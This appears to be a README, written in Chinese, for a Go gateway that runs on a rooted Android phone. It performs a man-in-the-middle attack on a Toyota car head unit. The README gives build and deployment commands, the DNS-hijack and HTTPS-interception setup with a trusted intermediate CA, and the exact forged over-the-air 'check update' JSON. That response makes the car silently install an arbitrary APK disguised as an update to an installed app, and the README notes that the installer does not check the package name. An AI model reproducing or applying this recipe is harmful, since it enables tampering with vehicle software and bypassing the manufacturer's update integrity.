# gateway — 车机网关（手机上运行的 Go 程序）

把手机变成车机的"中间人"：车机连上手机热点后，网关劫持 DNS、拦截 HTTPS，并伪造车机管家的「检查更新」响应，让它去下载并静默安装我们自己的 APK（助手）。

```
车机（车机管家 → 检查更新）──HTTPS──► 网关手机（热点网关 + DNS 劫持 + HTTPS 拦截）
                                        │  https://toyota23mm-ota.desaysv-iov.com/toyotagateway-23mm/sota/1.0/check
                                        │  响应被替换成"功能介绍有更新"
                                        ▼
                                   www/WhitelistHelper.apk（我们自己编译的助手）
```

## 编译

需要 Go 1.21+：

```bash
cd gateway && ./build.sh          # 产物 gateway_arm64（Android arm64，在手机上运行）
```

## 运行

在网关手机（已 root）上：

```bash
adb push gateway_arm64 /data/local/tmp/gateway
adb push scripts/gw_sota.sh /data/local/tmp/
adb push WhitelistHelper.apk /data/local/tmp/www/          # helper/ 构建出来的助手
adb push ca.json /data/local/tmp/ca.json                   # 你自己的中间 CA 材料，见下文
adb shell "su -c 'sh /data/local/tmp/gw_sota.sh'"
```

`scripts/` 里还有：`gw_watchdog.sh`（网关挂了自动拉起）、`gw_restart.sh`（重启网关）、`gw_swap.sh`（换二进制）、`deploy_payload.sh`（从电脑一键部署载荷）、`gw_safe.sh`（只清理 iptables，不启动网关）。

常用参数（完整列表见 `gateway.go` 的 `flag` 定义）：

| 参数 | 作用 |
|---|---|
| `-setup` | 配置 iptables 透明转发并启动 |
| `-www <目录>` | 下发目录：`/__apk/<文件名>` 从这里取文件 |
| `-ca-file <文件>` / `-ca <键名>` | 中间 CA 材料文件与选用哪一把（见下） |
| `-inject-sota` | 伪造 SOTA「检查更新」响应 |
| `-sota-apk <文件名>` | 要下发的 APK（www 目录里的文件名） |
| `-sota-target <包名>` | 伪装成哪个已安装应用的更新，默认 `com.huawei.hmsforcar.onlinemanual`（功能介绍） |
| `-sota-shape-file <文件>` | 写 `object`：`data` 是对象、数组在 `data.app_versions`（本车唯一被接受的形状） |
| `-dump '*'` / `-log <文件>` | 全量抓取请求 / 日志位置 |
| `-passthrough <域名后缀>` | 强制透传不解密（证书固定的站点、自己电脑依赖的域名） |

## 「检查更新」响应格式（实测）

车机 POST `https://toyota23mm-ota.desaysv-iov.com/toyotagateway-23mm/sota/1.0/check`，请求体带 `app_version_list`（车上已安装应用的包名/版本）。网关按下式回应，**`data` 必须是对象，数组放在 `data.app_versions` 里**（客户端 `CarModelUtils.httpMode`：`getJSONObject("data").getJSONArray("app_versions")`）：

```json
{
  "trace_id": "1764576000000000000",
  "code": 200,
  "message": "check success",
  "data": {
    "app_versions": [
      {
        "app_name": "功能介绍",
        "description": "系统更新",
        "file_name": "WhitelistHelper.apk",
        "full_file_size": 63255,
        "full_md5": "<文件的 md5>",
        "full_url": "https://toyota23mm-ota.desaysv-iov.com/__apk/WhitelistHelper.apk",
        "package_name": "com.huawei.hmsforcar.onlinemanual",
        "release_note": [{"description": "系统更新", "language": "zh"}],
        "sota_version": "1",
        "target_version_code": 20003304,
        "target_version_name": "…",
        "task_id": "20261201001",
        "update_date": 1764576000000,
        "version_code": 20003304,
        "version_name": "…"
      }
    ]
  }
}
```

`package_name` 必须是车机已安装、且出现在请求清单里的应用（安装器不校验下载到的 APK 的包名是否与之一致，所以装进去的可以是任意新包）；版本号取请求里该应用的 `version_code + 1`，`full_md5` / `full_file_size` 网关自动计算。之前试过的十几种把数组直接当 `data` 的写法全部被客户端忽略（显示"无更新"）。

## 中间 CA 材料（`-ca-file`）

HTTPS 拦截需要一把**车机信任库认可**的中间 CA 及其私钥。本仓库不附带任何私钥，运行时由使用者自备，JSON 格式（证书与私钥均为 base64 的 DER）：

```json
{
  "myca": {
    "cn": "Example Intermediate CA",
    "d": 1,
    "cert": "<中间 CA 证书，base64 DER>",
    "cross": "<交叉证书 / 链尾证书，base64 DER>",
    "key": "<中间 CA 私钥，base64 SEC1>"
  }
}
```

启动时 `-ca-file /data/local/tmp/ca.json -ca myca`。不带 `-ca-file` 网关会拒绝启动。
